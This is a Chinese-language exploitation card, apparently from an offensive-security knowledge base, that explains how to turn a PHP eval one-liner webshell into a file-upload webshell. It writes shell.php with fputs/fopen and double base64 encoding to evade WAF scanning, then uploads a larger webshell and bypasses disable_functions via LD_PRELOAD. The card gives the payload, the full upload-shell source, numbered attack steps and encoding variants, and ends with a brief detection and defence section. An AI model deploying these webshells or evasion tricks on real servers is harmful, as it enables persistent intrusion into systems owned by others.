---
id: web-php-webshell-one-liner-fputs-upload-shell-double-base64
title: eval 型一句话木马写上传页马：?a=fputs(fopen(base64_decode(c2hlbGwucGhw),w),base64_decode(base64_decode(...))) 写出 move_uploaded_file 的 multipart 上传页，再用它传大马
type: scenario
domain: web
path: web/php
technique: php-one-liner-fputs-write-upload-shell-double-base64
tags:
- php
- webshell
- one-liner
- upload
- fputs
- base64
- disable-functions
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1304
  verified_at: '2026-12-15T18:38:39+08:00'
  notes: 已对照原文（含全部 8 张图）核对：?a=fputs(fopen(base64_decode(c2hlbGwucGhw),w),...双层 base64) 载荷、01 上传页 Local file 表单、02 大马无输出、03 bypass_disablefunc.php?cmd=whoami 输出 www 均一致；本地双层 base64 解码验证内层上传页确为 485 字节，move_uploaded_file 用 basename($_FILES['upload_file']['name']) 原名落盘、input name=upload_file，与卡内 PoC 整理一致。原文未写明一句话木马源码（仅由 ?a= 参数推断），卡内以「a 参数可控的 eval 型一句话」表述可接受。无比赛名，无 sources 字段，domain=web 与 path=web/php 一致；非组件类，未设 affected_versions。dedup 复核与 dedup_review 一致（排除自身后仅 web-php-rce-upload-chr-ascii-webshell-waf-bypass 为 related，不同链）。LD_PRELOAD bypass/DirtyCow/msfvenom 三处 dedup merge 跳过，候选卡均存在且覆盖同场景，处理正确。
url: /docs/web/php/web-php-webshell-one-liner-fputs-upload-shell-double-base64/
draft: false
kb_aliases:
- 一句话写上传马
- 一句话木马写上传页
- fputs fopen base64 写马
- 双层 base64 写上传马
- eval 一句话升级上传页
---

## 一句话结论

已有 eval 型一句话木马（`a` 参数可控）但无法执行系统命令/不能直接传大文件时，可让一句话本身用 `fputs(fopen(base64_decode('c2hlbGwucGhw'),'w'), base64_decode(base64_decode('...')))` 在 Web 目录写出 `shell.php` 上传页马——它就是一个 multipart 表单 + `move_uploaded_file($_FILES['upload_file']['tmp_name'], basename($_FILES['upload_file']['name']))`，按原文件名直接把上传文件落盘，随后用它传任意大马（原文传 297.php）。

## 原理

- `fputs`/`fopen` 是 PHP 内置文件 API，一般不在 `disable_functions` 里（原文场景只是禁了系统命令函数）；一句话能执行 PHP 代码即可写文件。
- 文件名和内容都走 base64：文件名 `c2hlbGwucGhw` 解码为 `shell.php`；内容用 `base64_decode(base64_decode(...))` 双层混淆，躲开对明文 webshell 关键字的 WAF/查马。
- 写出的小上传页没有扩展名/内容校验：空提交时打印 `<form ENCTYPE='multipart/form-data'>`（file 域 name=upload_file）；有文件时 `move_uploaded_file($temp, $file)`，$file 取 `basename($_FILES['upload_file']['name'])`，上传文件名原样落盘 → 任意文件上传（传大马、传 .php）。
- 原文上传页界面即一个 "Local file: 选择文件 [Upload]" 页面。

## 触发条件

- 已有一个能执行 PHP 的入口（eval 型一句话、`?a=` 参数可控）且 `fputs`/`fopen` 未被禁用。
- PHP 进程对 Web 目录可写。
- 后续能用该上传页把大马/WebShell 放到可访问目录。

## 利用步骤

1. 给一句话发送 `a` 参数（原文 payload 为 `fputs(fopen(base64_decode(c2hlbGwucGhw),w),base64_decode(base64_decode(UE5...)))`，URL 里的 base64 已去掉等号/填充）。
2. 访问生成的 `/shell.php`，看到 "Local file: ... Upload" 上传表单。
3. 选大马文件（原文 297.php）提交 multipart POST（`upload_file`）→ move_uploaded_file 按原名落盘。
4. 访问大马，若不能执行命令则继续用 disable_functions 绕过（原文用 LD_PRELOAD 的 bypass_disablefunc.php 拿到 whoami=www）。

## PoC

```php
// 一句话 "a" 参数的 payload（内层大 base64 省略；外层文件名解码为 shell.php）
fputs(fopen(base64_decode('c2hlbGwucGhw'), 'w'),
      base64_decode(base64_decode('<内层上传页的 base64，再 base64>')));
```

内层解码后为 485 字节的上传页，核心：

```php
<?php
@$temp = $_FILES['upload_file']['tmp_name'];
@$file = basename($_FILES['upload_file']['name']);
if (empty($file)) {
  echo "<form action='' method='POST' ENCTYPE='multipart/form-data'>\n";
  echo "Local file: <input type='file' name='upload_file'>\n";
  echo "<input type='submit' value='Upload'>\n</form>\n<pre>\n\n</pre>";
} else {
  if (move_uploaded_file($temp, $file)) { echo "File uploaded successfully.<p>\n"; }
  else { echo "Unable to upload " . $file . ".<p>\n"; }
}
?>
```

## 变体与关联

- 变体：写文件函数可换 `file_put_contents`/`fwrite`；文件名可写任意名；双层 base64 可换成 gzinflate/rot13/字符串拼接等绕 WAF 的编码。
- 关联：写入后 disable_functions 绕过（原文用 `github.com/zhinaonet/bypass_disablefunc_via_LD_PRELOAD` 的 `bypass_disablefunc.php?cmd=whoami`，输出 www）见 `web-php-rce-disable-functions-ld-preload`；一句话木马流量解析见 `defense-forensics-chopper-php-webshell-eval-base64-traffic`。
- 边界：`fputs/fopen` 被禁、目录不可写、或 `move_uploaded_file` 被禁时该上传页失效。

## 检测与防御

- 文件函数对一句话同样危险：disable_functions 同时考虑写文件函数，或用 open_basedir 限制；上传目录禁止 PHP 解析（Nginx `location ~ \.php$ { deny all; }`）。
- WAF/查马：关注 `a=` 等参数中的 `fputs(`/`fopen(`/`base64_decode(base64_decode(` 组合；监控 Web 目录新增 PHP 文件及 新出现的上传表单页。
- 上传接口要校验扩展名/内容，使用随机文件名并移出 Web 根。
